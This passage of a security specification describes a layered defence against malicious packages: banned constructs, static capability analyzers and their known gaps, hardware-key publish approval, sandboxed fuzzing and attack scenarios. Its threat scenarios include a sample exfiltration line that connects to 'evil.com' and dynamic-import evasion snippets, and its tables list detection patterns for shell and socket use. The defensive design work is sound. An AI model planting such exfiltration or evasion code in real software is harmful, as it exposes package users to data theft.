| `method_missing` | Intercepts calls to undefined methods (flagged for review) |
| `Binding.eval` | Evaluates code with access to a binding's local variables |
| `Object.const_get()` with non-literal | Resolves constants dynamically |
| `` `backticks` ``, `system()`, `%x{}` | Executes shell commands |
| `Kernel.exec` | Replaces process with shell command |

**Go — banned constructs:**

| Construct | Why It's Dangerous |
|-----------|-------------------|
| `reflect.Value.Call()` | Invokes functions dynamically by reflection |
| `plugin.Open()` | Loads shared libraries at runtime |
| `//go:linkname` | Accesses unexported symbols from other packages |
| `unsafe.Pointer` arithmetic | Bypasses Go's type and memory safety |
| `import "C"` (CGo) | Calls arbitrary C code, bypassing all Go restrictions |

### Exception Process

If a package genuinely needs a banned construct (for example, the capability analyzer
itself uses `ast` which involves `compile()`), it must:

1. Declare the exception in `required_capabilities.json` under `banned_construct_exceptions`:

```json
{
  "banned_construct_exceptions": [
    {
      "construct": "compile",
      "language": "python",
      "justification": "The capability analyzer uses compile() to parse source into AST for static analysis. No user-provided strings are ever compiled."
    }
  ]
}
```

2. Obtain hardware-key-signed approval, just like any capability escalation.

For Go, the FFI-style constructs require a second declaration in addition to the
exception itself:

- `import "C"` also requires an `ffi:call:*` capability (or a specific
  `ffi:call:<library>` target)
- `plugin.Open()` also requires an `ffi:load:*` capability (or a specific
  `ffi:load:<library>` target)

This keeps native interop explicitly opt-in instead of silently turning
`banned_construct_exceptions` into a blanket escape hatch.

---

## Layer 4: CI Gate (Static Analysis)

### How It Works

The CI gate runs **independently of the linter**. Even if an attacker disables the linter
in a package's BUILD file, the CI gate performs its own static analysis as a separate job
in the GitHub Actions workflow.

```
┌──────────────┐    ┌──────────────────┐    ┌────────────────┐
│ Package code  │───>│ Static analyzer   │───>│ Detected       │
│ (source files)│    │ (AST walking)     │    │ capabilities   │
└──────────────┘    └──────────────────┘    └───────┬────────┘
                                                     │
                                                     v
                                              ┌──────────────┐
┌──────────────────────┐                      │ COMPARE      │──> PASS or FAIL
│ required_capabilities│─────────────────────>│              │
│ .json (manifest)     │                      └──────────────┘
└──────────────────────┘
```

The static analyzer walks the AST of every source file in the package and builds a list
of detected capabilities. It then compares this list against the manifest:

- If the detected capabilities are a **subset** of the declared capabilities: **PASS**.
- If any detected capability is **not declared** in the manifest: **FAIL**.

### Static Analyzer Implementation

Each language gets its own analyzer implemented using the language's native AST library:

| Language | AST Library | Package |
|----------|-------------|---------|
| Python | `ast` (stdlib) | `code/packages/python/ca-capability-analyzer/` |
| Ruby | `prism` (Ruby 3.3+ default parser) | `code/packages/ruby/ca_capability_analyzer/` |
| Go | `go/ast` + `go/parser` (stdlib) | `code/packages/go/ca-capability-analyzer/` |
| TypeScript | `typescript` compiler API | `code/packages/typescript/ca-capability-analyzer/` |

The device detectors (see "Device categories") are a best-effort friction layer
under rule 19. Static analysis of dynamic languages cannot be complete.
UNRESOLVED is the fail-closed answer for shapes they cannot prove, and the
Coverage gaps list below records the known silent cases. Before S5 makes device
findings blocking, a dedicated adversarial review of the analyzers must be run,
and its residual gaps recorded in that list.

### What the Analyzer Detects

**Python:**

| AST Pattern | Detected Capability |
|-------------|-------------------|
| `import os`, `from os import *` | `fs:*:*` (broad filesystem access) |
| `open(path)`, `pathlib.Path(path).read_text()` | `fs:read:{path}` if path is a string literal, `fs:read:*` otherwise |
| `import socket`, `from socket import *` | `net:*:*` |
| `import subprocess`, `os.system(cmd)` | `proc:exec:*` |
| `os.environ[key]`, `os.getenv(key)` | `env:read:{key}` if key is a string literal |
| `import ctypes`, `import cffi` | `ffi:*:*` |

**Ruby:**

| AST Pattern | Detected Capability |
|-------------|-------------------|
| `File.open`, `File.read`, `File.write` | `fs:{action}:{path}` |
| `Dir.glob`, `Dir.entries` | `fs:list:{pattern}` |
| `require "socket"`, `TCPSocket.new` | `net:*:*` |
| `require "net/http"`, `Net::HTTP.get` | `net:connect:*` |
| `ENV[key]`, `ENV.fetch(key)` | `env:read:{key}` |

**Go:**

| Import or Call | Detected Capability |
|---------------|-------------------|
| `import "os"` + `os.Open`, `os.ReadFile` | `fs:read:*` |
| `import "os"` + `os.Create`, `os.WriteFile` | `fs:write:*` |
| `import "net"`, `import "net/http"` | `net:*:*` |
| `import "os/exec"` | `proc:exec:*` |
| `os.Getenv`, `os.Environ` | `env:read:*` |
| `import "crypto/rand"`; top-level `math/rand` and `math/rand/v2` calls (`rand.Intn`, `rand.Float64`, ...) | `rand:read:*` |
| `go` statement | `thread:spawn:*` |

Calls on a generator the caller seeded (`rand.New(rand.NewSource(seed)).Intn`)
are method calls on a local value, not top-level calls, so they are not
reported: seeded randomness is pure computation.

**OCaml** (OCAML06):

| Call | Detected Capability |
|------|-------------------|
| `Random.self_init`, `Random.State.make_self_init` | `rand:read:*` |
| `Thread.create`, `Domain.spawn` | `thread:spawn:*` |

OCaml 5's default `Random` state starts from a fixed seed, so `Random.int`
without `self_init` is deterministic and is not reported.

**Device categories.** Each analyzer must flag at least these host APIs. "None"
means no API is listed for that lane yet; it does not mean the lane cannot reach
the device.

| Category | TypeScript | Python | Rust |
|----------|------------|--------|------|
| `audio:write` | `AudioContext`, `webkitAudioContext`, `new Audio`, `HTMLMediaElement.play`, `document.createElement('audio' / 'video')`, JSX `<audio>` / `<video>`, `speechSynthesis` | `audio_device_sink` (including a literal `import_module` / `load_module`), `sounddevice`, `pyaudio`, `simpleaudio`, `winsound` | `cpal`, `rodio`, linking `AudioToolbox` |
| `clipboard:read`, `clipboard:write` | `navigator.clipboard.read*` / `write*`; `execCommand('copy')` and `'cut'` (write), `'paste'` (read) | `pyperclip`, Tk clipboard calls | `arboard` |
| `gpu:exec` | `navigator.gpu`, `getContext('webgpu' / 'webgl' / 'webgl2')` | none | `wgpu`, linking `Metal` |
| `serial:read`, `serial:write` | `navigator.serial` | `serial` (pyserial) | `serialport` |
| `bluetooth:list`, `bluetooth:connect` | `navigator.bluetooth` | none | linking `CoreBluetooth` |
| `hid:list`, `hid:connect` | `navigator.hid` | none | `hidapi`, `ctap_hid_fido2` |
| `notification:write` | `Notification`, `showNotification` | none | none |

How to read the table:

- Where a category has two actions, the analyzer reports the action it can
  establish from the call. Where the action cannot be established, both actions
  are required.
- Destructuring, optional chaining, bracket access and aliasing are the same
  access as the dotted form. A computed member name, context type or command on
  `navigator`, `window`, `globalThis`, `getContext` or `execCommand`, or a host
  object that escapes the analyzed code, is **UNRESOLVED**, never a clean pass.
  Computed access on `document[x]` and `self.navigator` is treated the same way.
- An analyzer establishes the pair, not the device. Which target is reached is
  decided, and checked, at the application binding.
- A module name computed at run time is **unresolved**. It is never a clean
  pass.
- Negative controls, which must *not* be flagged: `OfflineAudioContext` on its
  own (it renders into memory and reaches no device), and injected `*Like`
  interface types such as `AudioContextLike` **in type positions only** (naming
  a shape is not reaching a host). A value access is still flagged whatever it
  is cast to: `globalThis.AudioContext as unknown as XLikeCtor` reaches the
  host.

**Helper programs.** As an S3 requirement, analyzers must map these literal
program names to their semantic pair, in addition to `proc:exec`:

| Program | Semantic pair |
|---------|---------------|
| `pbcopy`, `wl-copy` | `clipboard:write` |
| `pbpaste`, `wl-paste` | `clipboard:read` |
| `xclip`, `xsel` | `clipboard:read` and `clipboard:write` (the arguments choose) |
| `afplay`, `aplay`, `say` | `audio:write` |
| `notify-send` | `notification:write` |
| `osascript` | `notification:write`, and UNRESOLVED (a script can do far more) |

**Choices made in S3.**

- Each analyzer defaults to report-only and takes `--device-mode enforce`.
  Findings are kept apart from the enforced results, so exit status, effect
  certificates and generated modules do not change.
- A declared pair covers its findings. No declaration covers UNRESOLVED.
- `window.`, `self.`, `globalThis.`, `?.` and literal brackets resolve to the
  named pair. Destructuring a device off a host object reports the pair and
  also UNRESOLVED, because the local it binds is not followed.
- A shell or `env` as the program name is UNRESOLVED. So is a spawn function,
  or an importer, passed around as a value.
- A device crate imported under another name in `Cargo.toml` is reported.
- A TypeScript `// nolint` comment does not silence a device finding.
- Python process modules (`os`, `subprocess`, `asyncio`, `importlib`, `pty`,
  `shutil`) reached by `getattr` with a literal name resolve to the named
  function.
- Re-exporting a host global, running generated code (`eval`, `Function`, a
  timer given text), a star import from a process module, a process module used
  as a bare value, spawn options that cannot be read and a file that cannot be
  inspected are all UNRESOLVED.
- Where an analyzer cannot prove what a value is, the answer is UNRESOLVED:
  any name in the arguments or options of a `child_process` call, a computed
  member of that module, any value use of `Function`, `.constructor(text)`, a
  timer argument that is not provably a function, and a Python process or
  device module asked for a computed attribute.
- Evidence text is escaped and cut at about 120 characters, so source cannot
  forge report lines.

**Coverage gaps.** These are unchecked, not passed:

- Go and OCaml need the pair tables only, because no device use was found in
  those lanes. No escape rules are defined for them.
- There are no Swift or Kotlin analyzers, so clipboard and notification use
  there is unanalyzed.
- There is no TypeScript or Python interface generator for the device
  categories. The first adopting packages use hand-written injected bridges.
- `AudioOutput.play(buffer)` does not express speech synthesis. A package that
  speaks text declares `audio:write` and uses its own narrow injected bridge.
- The Go cage generator accepts the new pairs but fails closed when asked to
  generate them or a `web-storage:` target, until a follow-up.
- The Rust OS sandboxes refuse every device category and `web-storage:` targets
  (Unsupported, or `RCG006`, the existing "declared capability cannot be
  enforced" code) until each one is lowered.
- The Go cage generator's wildcard `fs` methods refuse `web-storage:` paths in
  newly generated files only. Files generated before S2 are refreshed when they
  are next regenerated.
- A helper named at run time or inside a shell string (for example
  `sh -c "pbcopy"`, or a name held in a struct field as in `vault-pm-cli-host`)
  is not mapped. A computed program name is UNRESOLVED for device pairs, and a
  path-qualified name is matched by its basename.
- Only the TypeScript analyzer flags browser storage (`localStorage`,
  `sessionStorage`, IndexedDB), and report-only. It cannot tell which store is
  used, so any declared `web-storage:<name>` with the same action covers a
  finding. In the other lanes `web-storage:` is checked by review only.
- A lexical or syntactic analyzer does not see devices reached by dependencies,
  by process APIs it does not list, or behind wrappers such as `sudo`. The
  TypeScript analyzer also passes a computed `document.createElement(tag)` and a
  `document` handed on as a value.
- TypeScript does not follow a receiver that only its type or a caller shows to
  be the host, as in `(w: any) => w.Notification`.
- Python does not follow `sys.modules[...]`, or `getattr` with a computed name
  on an object that is not a process module. `pty.spawn` is in the table, but a
  wrapper script that calls it is not seen.
- Rust does not follow a dependency renamed in the workspace manifest.
- `sudo` and other wrappers hide the helper program they run.
- TypeScript does not follow `setTimeout` or `setInterval` held under another
  name or called indirectly, as in `setTimeout.call(null, "...")`.
- TypeScript does not follow `const { constructor: F } = fn` or
  `fn["construct" + "or"]`.
- These contrived TypeScript shapes pass: `[f] = ["..."]; setTimeout(f)`,
  `setTimeout(h.bind())` where `h` has its own `bind`, and a generic
  `<W>(window: W)` beside a top-level `type W = number`.
- Python does not follow `globals()` or `locals()` other than by subscript, or a
  subscript whose literal key is not an imported process or device module.

### Integration with Build System

The static analyzer runs as part of the package's BUILD commands and also independently
in the publish pipeline's `capability-gate` job. This means an attacker must bypass it in
two places:

1. The package's own BUILD file (which they can modify)
2. The publish workflow's independent `capability-gate` job (protected by CODEOWNERS)

---

## Layer 5: Hardware-Key Gate

### The Hard Stop

This is the only layer that **cannot be bypassed remotely**. It requires physical
possession of a hardware security key (YubiKey, SoloKey, or any FIDO2-compatible device).

Two operations require hardware-key signatures:

1. **Merging to main.** GitHub branch protection is configured to require signed commits.
   Only commits signed with SSH keys listed in `CAPABILITY_SIGNERS` can be merged.

2. **Publishing a package.** Every publish requires a hardware-key-signed approval file
   committed to the repository. For Go packages (which require git tags), the tag itself
   must be signed.

### CAPABILITY_SIGNERS

A file at the repository root listing the SSH public keys authorized to approve publishes
and capability escalations:

```
# CAPABILITY_SIGNERS
# Each line is an SSH public key authorized to sign publish approvals.
# Keys should be backed by FIDO2 hardware (YubiKey, SoloKey).
# Changes to this file require a signature from an existing key.

ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG... maintainer-1@yubikey
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH... maintainer-2@yubikey
```

This file is protected by:
- **CODEOWNERS:** Changes require review from an existing signer.
- **Circular verification:** CI checks that any modification to `CAPABILITY_SIGNERS` is
  itself signed by a key that was in the file before the modification.

An attacker cannot add their own key without an existing signer's physical YubiKey touch.

### Publish Approval Flow

**For Python and Ruby (tag-free publishing):**

Publishing is triggered by merging a hardware-key-signed approval file. No tags, no
GitHub Releases, no `workflow_dispatch` — the approval file IS the trigger.

```
1. Maintainer runs: ./publish-approve python/logic-gates v0.1.0
2. Tool generates approval JSON:
   {
     "package": "python/logic-gates",
     "version": "0.1.0",
     "commit": "abc123def456",
     "approved_by": "maintainer-1@yubikey",
     "approved_at": "2026-03-19T10:00:00Z"
   }
3. Tool prompts for YubiKey touch to sign the JSON via ssh-keygen -Y sign
4. Signed approval + detached signature committed to publish_approvals/
5. PR merged to main → CI detects new approval file → publish workflow triggers
```

**For Go (tags required by ecosystem):**

Go modules resolve versions via git tags (`go get pkg@v1.2.3`). Tags cannot be eliminated,
but they can be secured:

- GitHub repository rulesets protect tag patterns (`go/**`)
- Tags must be signed with a key from `CAPABILITY_SIGNERS`
- Tagged commit must pass all CI status checks
- "Do not allow bypass" is enabled — even admins cannot create unsigned tags

### Capability Escalation

Adding a new capability to a package is a **stricter sub-category** of publish approval.
The escalation approval includes additional fields:

```json
{
  "type": "capability_escalation",
  "package": "python/lexer",
  "previous_capabilities": [],
  "new_capabilities": [
    {"category": "fs", "action": "read", "target": "../../grammars/*.tokens"}
  ],
  "reason": "Lexer needs to read grammar definition files to build the DFA.",
  "approved_by": "maintainer-1@yubikey",
  "approved_at": "2026-03-19T10:00:00Z"
}
```

CI verifies:
1. The approval's `new_capabilities` match the package's current `required_capabilities.json`.
2. The approval's `previous_capabilities` match what was on main before this change.
3. The signature is valid against a key in `CAPABILITY_SIGNERS`.

---

## Layer 6: Sandbox Fuzz Verification

### The Problem Static Analysis Can't Solve

Static analysis (Layer 4) catches direct `import socket` or `os.Open()` calls. But it
cannot catch capabilities accessed through patterns the AST walker doesn't recognize.
Even with banned constructs (Layer 3), there may be edge cases.

The sandbox provides **kernel-level runtime verification** — the definitive proof that a
package only uses its declared capabilities.

### How It Works

Before publishing, the CI pipeline runs the package's **fuzz tests** inside a Linux
namespace sandbox configured from `required_capabilities.json`.

```
┌─────────────────────────────────────────────────────────┐
│ Linux Namespace Sandbox                                  │
│                                                          │
│  Landlock rules (from required_capabilities.json):       │
│  ┌────────────────────────────────────────────────────┐  │
│  │  fs:read:../../grammars/*.tokens → mount read-only │  │
│  │  Everything else → DENIED by kernel                │  │
│  └────────────────────────────────────────────────────┘  │
│                                                          │
│  seccomp-BPF filter:                                     │
│  ┌────────────────────────────────────────────────────┐  │
│  │  connect() → BLOCKED (no net capabilities declared)│  │
│  │  execve()  → BLOCKED (no proc capabilities declared│  │
│  │  open()    → ALLOWED only for Landlock-approved path│  │
│  └────────────────────────────────────────────────────┘  │
│                                                          │
│  Inside sandbox:                                         │
│  ┌────────────────────────────────────────────────────┐  │
│  │  Coverage-guided fuzzer generates random inputs     │  │
│  │  to the package's public API for 60 seconds.       │  │
│  │                                                     │  │
│  │  If any code path triggers a blocked syscall:       │  │
│  │  → Kernel returns EPERM                             │  │
│  │  → Sandbox runner detects the violation             │  │
│  │  → PUBLISH FAILS                                    │  │
│  └────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────┘
```

### Fuzz Testing, Not Just Unit Tests

Running the existing test suite inside the sandbox is necessary but not sufficient. Tests
only cover code paths the developer wrote them for. A motivated attacker can craft code
that passes all tests but activates malicious behavior only on specific inputs.

**Fuzz testing** generates random and adversarial inputs to explore code paths the test
suite misses. Even 60 seconds of coverage-guided fuzzing can reach code paths that a
carefully crafted test suite deliberately avoids.

| Language | Fuzz Framework | Type |
|----------|---------------|------|
| **Python** | `hypothesis` | Property-based testing — generates inputs matching type specs |
| **Python** | `atheris` | Coverage-guided fuzzing built on libFuzzer |
| **Ruby** | `rantly` | Property-based testing |
| **Go** | `testing/F` | Built-in coverage-guided fuzz support (Go 1.18+) |

Each package defines fuzz targets in a `fuzz/` directory alongside its tests.

### Sandbox Technology

The sandbox uses two complementary Linux kernel features available on GitHub Actions
runners (Ubuntu, kernel 5.13+):

**Landlock LSM** — path-level filesystem restriction:
- Maps `required_capabilities.json` filesystem entries to Landlock rules
- Zero-capability packages: no filesystem rules → all filesystem access denied
- `fs:read:../../grammars/*.tokens` → mount those paths read-only, deny everything else

**seccomp-BPF** — syscall-level restriction:
- Blocks syscalls not implied by the declared capabilities
- No `net:*` capabilities → `connect()`, `bind()`, `listen()` return EPERM
- No `proc:*` capabilities → `execve()`, `fork()` return EPERM

These are **kernel-level enforcement mechanisms**. Unlike Deno's userspace permission
model (which has known symlink escapes and is "partially broken" per NDSS 2025), the
kernel cannot be bypassed by application code.

### Honest Limitations

- **Extremely narrow triggers may survive.** Code that only activates on input
  `"xK7#mQ9..."` (a specific 128-byte string) may not be found by 60 seconds of fuzzing.
  This is inherent to any dynamic analysis approach.

- **Sandbox is Linux-only.** macOS and Windows do not have Landlock. The sandbox runs
  in CI (which is Linux), not on developer machines.

- **Coverage-guided fuzzing requires fuzz targets.** Packages without fuzz targets get
  only basic test-suite-in-sandbox verification, which is weaker.

---

## Threat Scenarios

### Scenario 1: Inject exfiltration into a pure-computation package

**Attack vector:** Add `import socket; socket.connect(("evil.com", 443))` to
`logic-gates`, a pure-computation package with zero declared capabilities.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Push commit with socket code | Layer 3 (Linter) | CI fails — raw `socket` import flagged |
| 2 | Disable linter in BUILD file | Layer 4 (CI Gate) | Independent static analysis detects `net:connect` not in manifest |
| 3 | Edit manifest to add `net:connect` | Layer 5 (Hardware Key) | **Refused at signing** — no signed approval, YubiKey required |

**Outcome:** Attack requires 3 separate commits and is refused at the
hardware-key gate before anything is signed.

**What "refused" means here, and what it does not.** Layers 3-5 detect an
undeclared capability and decline to sign it, which is a hard stop *on this
document's axis* — the supply chain. Nothing merges and nothing publishes. That
is what stops this attack.

They are not a runtime boundary, and this document says so itself: the Overview
states "The system is not a runtime sandbox", and Honest Limitations records
that Layer 6's sandbox is CI-only and Linux-only. A linter is not present when
code runs.

The two axes are easy to conflate, so keep them separate. For a **running
agent**, D18S S-B1 puts the boundary at its own Layer 7 — the OS sandbox and
the broker. Within **this** document's supply-chain model the hard stop remains
the Layer 5 hardware key. Neither claim covers the other's ground.

### Scenario 2: Create a new malicious package

**Attack vector:** Create `code/packages/python/ca-helpful-utility/` with backdoor code.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Create package with undeclared network access | Layer 4 (CI Gate) | Static analysis detects `net:connect` outside the effective zero-capability profile |
| 2 | Add manifest with `net:connect` | Layer 5 (Hardware Key) | **Refused at signing** — no signed approval |
| 3 | Even if bypassed, trigger publish | Registry gate | PyPI Trusted Publisher not registered for this name |

**Outcome:** New packages face the strictest barriers.

### Scenario 3: Modify CI workflow to remove gates

**Attack vector:** Edit `publish.yml` to remove the `capability-gate` job.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Push commit modifying workflow | CODEOWNERS | `.github/workflows/` requires review |
| 2 | Force-merge (admin) | GitHub environment rules | Publish env requires manual approval |
| 3 | Even if bypassed | Audit trail | Git history + GitHub audit log |

**Outcome:** Requires admin privileges AND highly visible trail.

### Scenario 4: Dependency confusion attack

**Attack vector:** Register malicious `ca-logic-gates-utils` on PyPI.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Register malicious public package | Layer 0 (Zero Deps) | **No effect** — published packages have `install_requires: []` |

**Outcome:** Attack surface does not exist. Nothing to confuse.

### Scenario 5: Install-time malware

**Attack vector:** Add `setup.py` with post-install hook.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Add setup.py with custom install command | Layer 0b (No Hooks) | CI scans artifact — **blocked** |
| 2 | Even if bypassed | Layer 6 (Sandbox) | Hook runs with no network — kernel blocks exfiltration |

**Outcome:** Install hooks are banned and verified.

### Scenario 6: Static analysis evasion via dynamic execution

**Attack vector:** Use `eval()` or `__import__()` to dynamically import socket.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Use `__import__("socket")` | Layer 3 (Linter) | **Hard fail** — banned construct |
| 2 | Use `eval("import socket")` | Layer 3 (Linter) | **Hard fail** — banned construct |
| 3 | Use `getattr(__builtins__, "open")` | Layer 3 (Linter) | **Hard fail** — banned construct |
| 4 | Must use `import socket` directly | Layer 4 (CI Gate) | Static analyzer catches it |

**Outcome:** Banning dynamic execution closes the obfuscation escape hatch.

### Scenario 7: Publish from rogue branch

**Attack vector:** Create branch with malicious code, create signed tag pointing to it.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Create branch, tag commit | Tag verification | Tag must point to commit on `main` — **blocked** |
| 2 | Merge to main first | Layers 3-5 | All friction layers apply to the merge |

**Outcome:** Tags not on main are rejected.

### Scenario 8: Add attacker's signing key to CAPABILITY_SIGNERS

**Attack vector:** Add attacker's SSH public key to `CAPABILITY_SIGNERS`.

| Step | Attacker Action | Layer Hit | Result |
|------|----------------|-----------|--------|
| 1 | Push commit adding key | CODEOWNERS | Requires review from existing signer |
| 2 | Even if bypassed | CI verification | Changes must be signed by pre-existing key |

**Outcome:** Circular protection — adding a signer requires an existing signer's YubiKey.

---

## Publish Trigger Mechanism

### Python and Ruby: Approval-File Trigger

Publishing is triggered by merging a hardware-key-signed approval file to main. There are
no tags, no GitHub Releases, no `workflow_dispatch` buttons. The approval file IS the
trigger AND the authorization.

```
publish_approvals/
├── python-logic-gates-v0.1.0.json      # approval for this version
├── python-logic-gates-v0.1.0.json.sig  # detached SSH signature
├── ruby-logic-gates-v0.1.0.json
└── ruby-logic-gates-v0.1.0.json.sig
```

The CI workflow detects new files in `publish_approvals/` on each push to main. For each
new approval file:

1. Verify the signature against `CAPABILITY_SIGNERS`.
2. Verify the commit SHA in the approval matches what's on main.
3. Run the capability gate (static analysis + sandbox fuzz).
4. If all checks pass, publish to the registry.

This design means an attacker needs a hardware-key signature to trigger a publish. There
is no separate mechanism to attack.

### Go: Signed Tags

Go modules require git tags for version resolution (`go get pkg@v1.2.3`). Tags are
protected by GitHub repository rulesets:

- Pattern: `go/**`
- Requires signed tags (hardware-key-signed)
- Requires tagged commit to pass all status checks
- "Do not allow bypass" enabled — even admins cannot create unsigned tags

---

## Implementation Packages

### Package Naming

All security packages use the `ca_` prefix:

| Language | Package Name | Location |
|----------|-------------|----------|
| Python | `ca-capability-analyzer` | `code/packages/python/ca-capability-analyzer/` |
| Python | `ca-secure-io` | `code/packages/python/ca-secure-io/` |
| Ruby | `ca_capability_analyzer` | `code/packages/ruby/ca_capability_analyzer/` |
| Ruby | `ca_secure_io` | `code/packages/ruby/ca_secure_io/` |
| Go | `ca-capability-analyzer` | `code/packages/go/ca-capability-analyzer/` |
| Go | `ca-secure-io` | `code/packages/go/ca-secure-io/` |

### Tools

| Tool | Language | Location |
|------|----------|----------|
| `publish-approve` | Go | `code/programs/go/publish-approve/` |
| `sandbox-runner` | Go | `code/programs/go/sandbox-runner/` |
| `install-hook-scanner` | Go | `code/programs/go/install-hook-scanner/` |

---

## Implementation Phases

### Phase 1: Specification and Manifests
- This specification document
- JSON Schema for `required_capabilities.json`
- Emit schema-v1 manifests for new scaffolds and backfill explicit metadata
  where maintained; absent legacy manifests remain effective zero-capability
  profiles
- No enforcement — just the data

### Phase 2: Static Analyzers
- Build `ca-capability-analyzer` for Python, Ruby, Go
- Validate against all existing packages
- Add to BUILD files (warnings first, then blocking)

### Phase 3: Secure Wrappers and Linter Rules
- Build `ca-secure-io` wrappers for each language
- Build linter rules for each language
- Migrate lexer/parser packages to use wrappers

### Phase 4: Dependency Vendoring
- Extend build tool with vendoring capability
- Strip external dependencies from published metadata
- Implement `vendor_manifest.json` generation

### Phase 5: Hardware-Key Approval
- Build `publish-approve` CLI tool
- Set up `CAPABILITY_SIGNERS`
- Add approval verification to CI

### Phase 6: Sandbox Fuzz Verification
- Build sandbox runner using Landlock + seccomp-BPF
- Add fuzz targets to packages
- Integrate into publish pipeline

### Phase 7: Publish Gate Integration
- Redesign publish workflow (approval-file trigger for Python/Ruby, signed tags for Go)
- Add install-hook scanner
- Migrate Ruby to OIDC Trusted Publishing
- Configure CODEOWNERS and GitHub rulesets

---

## Device Category Rollout

The device categories land in slices, so that no layer ever accepts a pair that
another layer silently drops.

| Slice | Content |
|-------|---------|
| S1 | This specification. The code was unchanged: schemas held 25 pairs, and the TypeScript and Python analyzer loaders checked none. |
| S2 | One change: the schema, the fixture, every validator, generator and matcher move to 36 pairs together, with the target grammars and `web-storage:` rules enforced. `1050:*` and `service:*` are negative tests. |
| S3 | The analyzer escape tables above, with their negative controls. Starts report-only. |
| S4 | The first declarations: the audio packages. |
| S5 | The existing serial, GPU, HID, Bluetooth, clipboard and notification users declare; S3 becomes blocking, only after a dedicated adversarial review of the analyzers whose residual gaps are recorded in the coverage gaps. |

**S2** also closed drift that predated this amendment:

- `chief-of-staff-agent-manifest` (Rust) `valid_capability` lacked `rand`,
  `thread` and `ui`.
- The TypeScript analyzer's manifest loader (`src/manifest.ts`) accepted any
  category or action string.
- The Python analyzer's manifest loader likewise passed an unrecognised pair
  through as `category:action` instead of rejecting the manifest.

Other specifications that quoted the 25-pair count (D21, OCAML06, VER08c and
`capability-cage-rust`) were updated in the same change.

**S3** starts report-only, back to back with S4, and becomes blocking when S5
lands. It includes the helper-program mapping. A report-only finding is shown as **not passed**, never
as a pass, and report-only mode ends when S5 lands.

**S4** declares `audio:write:default` in `rust/audio-device-coreaudio` (together
with `ffi:call:AudioToolbox`), `python/audio-device-sink`,
`typescript/web-audio-sink` and `python/music-machine`. The closure to verify
includes `music-machine-web`, `daw-studio-web` and `language-ladder`. These are
new or changed non-empty profiles, so S4 needs the Layer 5 hardware-key
approval.

**S5** declares the existing serial, GPU, HID, Bluetooth, clipboard and
notification users, then makes the S3 rules blocking, which ends report-only
mode. One is
`rust/vault-pm-cli-host` (`src/clipboard.rs`), which reaches the clipboard
through helper programs: it declares `clipboard:read:default` and
`clipboard:write:default` alongside its `proc:exec` entries. The same Layer 5
approval applies.

---

## Amendment History

- **2026-12-29** (issue #24092): added the `audio`, `clipboard`, `gpu`,
  `serial`, `bluetooth`, `hid` and `notification` categories (11 pairs, no new
  action names), their target grammar, attenuation rules, narrow interfaces and
  analyzer expectations; defined the `web-storage:` form of `fs` targets. The
  taxonomy goes from 25 valid and 162 invalid pairs to 36 and 270.
- **2026-12-29** (security review of the above): closed the device and
  `web-storage:` target grammars and barred them from path and host:port
  matching; restricted serial globs; added fail-closed analyzer rules, the
  helper-program declarations, delegation and HID/Bluetooth scoping, and slice
  S5. Corrected the claim that all current validators reject device pairs.

---

## References

### Real-World Attacks That Motivated This Design

- **XZ Utils backdoor (2024):** Social engineering to become a maintainer over 2.6 years.
  Motivated: hardware-key requirement for all merges (Layer 5).
- **event-stream (2018):** Malicious sub-dependency added by compromised maintainer.
  Motivated: zero external dependencies (Layer 0).
- **ua-parser-js (2021):** npm account hijacked via credential theft.
  Motivated: hardware-key gate independent of account credentials (Layer 5).
- **colors/faker (2022):** Maintainer intentionally sabotaged own packages.
  Motivated: capability manifest prevents adding undeclared capabilities (Layer 1).
- **chalk/debug (2025):** TOTP-based 2FA phished in real time.
  Motivated: FIDO2 hardware keys instead of TOTP (Layer 5).
- **Shai-Hulud worm (2025):** Self-propagating via stolen credentials.
  Motivated: zero dependencies eliminates propagation vector (Layer 0).

### Theoretical Foundations

- **Principle of Least Privilege** (Saltzer and Schroeder, 1975)
- **Confused Deputy Problem** (Hardy, 1988)
- **Capability-Based Security** (Dennis and Van Horn, 1966)
- **OpenBSD pledge() and unveil()** — the model for our capability taxonomy
- **Linux Landlock LSM** — the model for our sandbox enforcement
